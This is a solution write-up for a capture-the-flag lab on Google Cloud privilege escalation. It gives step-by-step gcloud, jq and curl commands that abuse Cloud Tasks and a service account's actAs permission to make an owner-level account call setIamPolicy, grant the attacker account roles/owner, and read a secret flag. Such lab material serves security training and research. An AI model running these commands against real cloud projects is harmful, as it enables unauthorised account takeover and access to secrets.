# Solution: gcp-cloudtasks-001

## Summary

Create a Cloud Tasks queue, then enqueue an HTTP task pinned to `target_sa` via `oauthToken`, targeting `cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy`. When the task dispatches (immediately — no cron schedule), the Cloud Tasks service agent sends the HTTP request authenticated as `target_sa` (which holds `roles/owner`), mutating the project IAM policy to add `starting_sa` as `roles/owner`. Then read the flag using `starting_sa`'s own newly elevated credentials.

---

## Step 1: Establish Identity and Confirm No Privilege

```bash
# Confirm starting_sa identity
gcloud auth print-access-token --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com

# Confirm starting_sa cannot read the flag
gcloud secrets versions access latest --secret=pl-gcp-cloudtasks-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

---

## Step 2: Identify the Attack Path

Enumerate SA IAM policies to find one where `starting_sa` holds `iam.serviceAccounts.actAs`:

```bash
gcloud iam service-accounts list --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com

gcloud iam service-accounts get-iam-policy pl-prod-ct001-target@PROJECT_ID.iam.gserviceaccount.com \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

Confirm target_sa has `roles/owner`:

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json | jq '.bindings[] | select(.role == "roles/owner")'
```

---

## Step 3: Build the setIamPolicy Request Body

Get the current project IAM policy (use an identity with `resourcemanager.projects.getIamPolicy`):

```bash
gcloud projects get-iam-policy PROJECT_ID --format=json > /tmp/current_policy.json
```

Build the modified policy (adds `starting_sa` to `roles/owner`):

```bash
STARTING_SA_MEMBER="serviceAccount:pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com"

jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
' /tmp/current_policy.json > /tmp/modified_policy.json

# Wrap in the setIamPolicy envelope
jq -n --argjson p "$(cat /tmp/modified_policy.json)" '{"policy": $p}' > /tmp/setiam_body.json
```

---

## Step 4: Create the Cloud Tasks Queue

```bash
gcloud tasks queues create pl-ct001-attack-queue \
    --location=REGION \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

A freshly created queue starts in RUNNING state and dispatches tasks immediately. Give it a few seconds before enqueuing.

---

## Step 5: Enqueue the Malicious HTTP Task

```bash
gcloud tasks create-http-task pl-ct001-attack-task \
    --queue=pl-ct001-attack-queue \
    --location=REGION \
    --url="https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy" \
    --method=POST \
    --header="Content-Type:application/json" \
    --body-content="$(cat /tmp/setiam_body.json)" \
    --oauth-service-account-email="pl-prod-ct001-target@PROJECT_ID.iam.gserviceaccount.com" \
    --oauth-token-scope="https://www.googleapis.com/auth/cloud-platform" \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

`iam.serviceAccounts.actAs` on `target_sa` is enforced at this step. The task dispatches immediately.

**Raw API alternative** (technique minimum — no `resourcemanager.projects.get` needed):

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com)
BODY_B64=$(openssl base64 -A < /tmp/setiam_body.json)

# (queue create omitted for brevity — POST to .../queues with {"name": ".../queues/pl-ct001-attack-queue"})

curl -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d "$(jq -n --arg b64 "$BODY_B64" '{
    task: {
      httpRequest: {
        url: "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy",
        httpMethod: "POST",
        headers: {"Content-Type": "application/json"},
        body: $b64,
        oauthToken: {
          serviceAccountEmail: "pl-prod-ct001-target@PROJECT_ID.iam.gserviceaccount.com",
          scope: "https://www.googleapis.com/auth/cloud-platform"
        }
      }
    }
  }')" \
  "https://cloudtasks.googleapis.com/v2/projects/PROJECT_ID/locations/REGION/queues/pl-ct001-attack-queue/tasks"
```

---

## Step 6: Verify the IAM Mutation

```bash
# Wait ~30-60s for the task to dispatch and IAM to propagate, then verify
gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
# Should include: "serviceAccount:pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com"
```

## Capture the Flag

Read the CTF flag using starting_sa's own (newly elevated) credentials:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-cloudtasks-001-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-ct001-start@PROJECT_ID.iam.gserviceaccount.com
```

---

## Why This Works

1. **`iam.serviceAccounts.actAs` at task creation time**: Cloud Tasks enforces actAs when you specify `httpRequest.oauthToken.serviceAccountEmail` — the same check Cloud Build, Cloud Run and Cloud Scheduler enforce. Without actAs on `target_sa`, the task creation is rejected.

2. **Cloud Tasks service agent**: When the Cloud Tasks API is enabled, GCP creates a service agent (`service-PROJECT_NUMBER@gcp-sa-cloudtasks.iam.gserviceaccount.com`) and grants it `roles/cloudtasks.serviceAgent`, which lets it mint tokens for ANY SA in the project to authenticate the task's HTTP call — no explicit grant to the service agent is needed.

3. **googleapis.com restriction**: Cloud Tasks' `oauthToken` only works for `googleapis.com` target URIs. This prevents direct token exfiltration to attacker-controlled endpoints, but the IAM mutation attack is not blocked by it. (The `oidcToken` variant can reach arbitrary HTTPS endpoints — see `gcp-cloudtasks-002`.)

4. **No cron schedule**: Unlike Cloud Scheduler, Cloud Tasks dispatches the task immediately on creation (subject to queue rate limits) — no schedule and no force-run step are required.

5. **setIamPolicy as target_sa**: `target_sa` holds `roles/owner`, which includes `resourcemanager.projects.setIamPolicy`. The task calls this endpoint authenticated as `target_sa`, so it succeeds. The IAM mutation adds `starting_sa` to `roles/owner` without any manual step.

6. **No token theft required**: Unlike Cloud Build, the attacker never sees `target_sa`'s bearer token. The win is the IAM binding change, not credential theft.
